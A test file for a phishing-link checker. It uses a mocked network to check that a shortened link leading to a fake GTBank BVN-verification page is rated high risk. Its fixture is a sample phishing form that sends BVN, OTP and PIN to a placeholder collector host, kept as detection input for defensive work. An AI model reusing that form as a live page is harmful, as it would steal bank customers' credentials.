process.env.URLHAUS_AUTH_KEY = "test-key";
// End-to-end analysis with the network mocked: shortener → phishing page.
import { describe, expect, it, vi } from "vitest";

const PHISH_HTML = `<html><head><title>GTBank Internet Banking - Verify BVN</title></head><body>
<form action="https://collector.example-bad.ru/post.php" method="post">
<label>Enter your BVN</label><input name="bvn"><input name="otp" placeholder="OTP"><input type="password" name="pin">
</form><a href="https://wa.me/2348000000000">Chat</a></body></html>`;

function res(status: number, headers: Record<string, string>, body = "") {
  return new Response(body, { status, headers });
}

vi.mock("@netlify/blobs", () => ({
  getStore: () => ({ get: async () => ({ fetchedAt: "2026-12-09", urls: ["http://known-bad.example.top/x"] }) }),
}));

vi.mock("undici", () => {
  class Agent {}
  const fetch = vi.fn(async (url: string) => {
    if (url.startsWith("https://urlhaus-api.abuse.ch")) return res(200, {}, "# feed\n\"1\",\"2026-12-09\",\"http://known-bad.example.top/x\",\"online\",\"\",\"malware_download\",\"\",\"\",\"\"\n");
    if (url.startsWith("https://openphish.com")) return res(200, {}, "");
    if (url.startsWith("https://rdap.org/domain/gtbank-bvn-check.xyz"))
      return res(200, { "content-type": "application/rdap+json" }, JSON.stringify({ events: [{ eventAction: "registration", eventDate: new Date(Date.now() - 4 * 86400000).toISOString() }] }));
    if (url.startsWith("https://rdap.org")) return res(404, {});
    if (url.startsWith("https://crt.sh")) return res(200, {}, "[]");
    if (url === "http://bit.ly/abc") return res(301, { location: "https://gtbank-bvn-check.xyz/verify" });
    if (url === "https://gtbank-bvn-check.xyz/verify") return res(200, { "content-type": "text/html" }, PHISH_HTML);
    if (url === "http://known-bad.example.top/x") return res(200, { "content-type": "text/html" }, "<title>hi</title>");
    if (url === "https://www.gtbank.com/") return res(200, { "content-type": "text/html" }, "<title>GTBank</title>");
    return res(404, {});
  });
  return { Agent, fetch };
});

const { runCheck } = await import("@/lib/analyse");

describe("runCheck (mocked network)", () => {
  it("follows a shortener to a BVN-harvesting page and rates it high", async () => {
    const r = await runCheck("Your BVN is restricted, verify now: bit.ly/abc", { useAi: false });
    expect(r.level).toBe("high");
    const u = r.urls[0];
    expect(u.finalUrl).toBe("https://gtbank-bvn-check.xyz/verify");
    expect(u.redirectChain.length).toBe(2);
    expect(u.domainAgeDays).toBe(4);
    const ids = r.reasons.map((s) => s.id);
    expect(ids).toEqual(expect.arrayContaining(["secrets_on_unofficial", "very_new_domain", "form_elsewhere", "redirect"]));
    expect(r.summary).not.toMatch(/is safe/i);
  });

  it("flags a link on a threat list", async () => {
    const r = await runCheck("http://known-bad.example.top/x", { useAi: false });
    expect(r.level).toBe("high");
    expect(r.reasons[0].id).toBe("threat_list_url");
  });

  it("keeps the official bank site low and never says safe", async () => {
    const r = await runCheck("https://www.gtbank.com/", { useAi: false });
    expect(r.level).toBe("low");
    expect(r.headline).not.toMatch(/safe/i);
    expect(r.whatToDo.join(" ")).toMatch(/doesn't prove it's safe/);
  });

  it("refuses private addresses without fetching", async () => {
    const r = await runCheck("http://127.0.0.1:8080/admin", { useAi: false });
    expect(r.urls[0].fetchError).toMatch(/private/);
  });
});
